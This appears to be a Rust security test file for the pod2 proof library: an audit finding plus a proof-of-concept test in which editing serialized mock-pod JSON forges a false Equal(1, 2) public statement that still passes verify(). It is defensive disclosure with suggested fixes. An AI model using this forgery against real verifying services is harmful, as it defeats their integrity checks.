//! # Finding 001 (High): mock pods are accepted by the default deserializer and verify with arbitrary public statements
//!
//! ## Where
//!
//! - `src/middleware/pod_deserialization.rs` (the default registry) registers
//!   `PodType::MockEmpty` (102) and `PodType::MockMain` (101) next to the real `Empty` and `Main`
//!   types, unconditionally under `backend_plonky2`.
//! - `MockMainPod::verify` (`src/backends/plonky2/mock/mainpod.rs`, ~L241-323) re-checks the
//!   private statement and operation table. It never checks that the serialized
//!   `public_statements` and `public_statements_mt` (taken from JSON in `deserialize_data`,
//!   ~L386-418) equal the statements flagged public in that table.
//! - `MockEmptyPod::verify` always returns `Ok`.
//! - Nothing in `frontend::MainPod::try_from(SerializedMainPod)` or in `Pod::verify` rejects
//!   `is_mock()`.
//!
//! ## Impact
//!
//! Anyone can take a serialized pod, set `podType = [101, "MockMain"]` and put arbitrary
//! statements, for example `Equal(1, 2)`, in `data.public_statements`. Deserializing and calling
//! `verify()` then succeeds. Any service that deserializes and verifies untrusted pods accepts
//! arbitrary statements, which breaks pod2 invariant 1 ("all statements that a pod outputs follow a
//! truthful derivation") completely.
//!
//! ## Suggested fix
//!
//! - Don't register the mock deserializers by default: put them behind a test or explicit
//!   feature, or a separate registry.
//! - Make `MockMainPod::verify` recompute the public statements and their root from
//!   `statements_is_pub` and `statements` (plus inherited pod0 statements), and compare.
//! - Offer a hardened API, e.g. `verify_with(expected_params, expected_vd_root)`, that also
//!   requires `pod_type == Main && !is_mock()`.

use crate::{
    backends::plonky2::{
        mainpod::{self, statements_mt},
        mock::mainpod::MockProver,
    },
    frontend::{self, MainPodBuilder, SerializedMainPod},
    middleware::{
        register_mock_deserializers, NativePredicate, Params, Predicate, Statement, StatementArg,
        VDSet, Value, ValueRef,
    },
};

/// PoC: forge `Equal(1, 2)` as a public statement of a mock pod. The forged pod passes
/// `MainPod::try_from` and `verify()`.
#[test]
#[should_panic(expected = "forged public statement is not verified by MockPod")]
fn poc_mock_pod_forgery_via_deserialization() {
    register_mock_deserializers();
    let params = Params {
        max_input_pods: 0,
        max_open_input_statement_ops: 0,
        ..Default::default()
    };
    let vd_set = VDSet::new(&[]);
    let builder = MainPodBuilder::new(&params, &vd_set);
    let pod = builder.prove(&MockProver {}).unwrap();
    let ser: SerializedMainPod = pod.into();
    let mut json = serde_json::to_value(&ser).unwrap();

    // Forge a false statement: Equal(1, 2)
    let forged = mainpod::Statement(
        Predicate::Native(NativePredicate::Equal),
        vec![
            StatementArg::Literal(Value::from(1)),
            StatementArg::Literal(Value::from(2)),
        ],
    );
    json["data"]["public_statements"] = serde_json::to_value(vec![forged.clone()]).unwrap();
    json["data"]["public_statements_mt"] = serde_json::to_value(statements_mt(&[forged])).unwrap();

    let ser2: SerializedMainPod = serde_json::from_value(json).unwrap();
    let pod2 = frontend::MainPod::try_from(ser2).unwrap();
    assert!(pod2.public_statements.contains(&Statement::Equal(
        ValueRef::Literal(Value::from(1)),
        ValueRef::Literal(Value::from(2))
    )));
    pod2.pod
        .verify()
        .expect("forged public statement is not verified by MockPod");
}
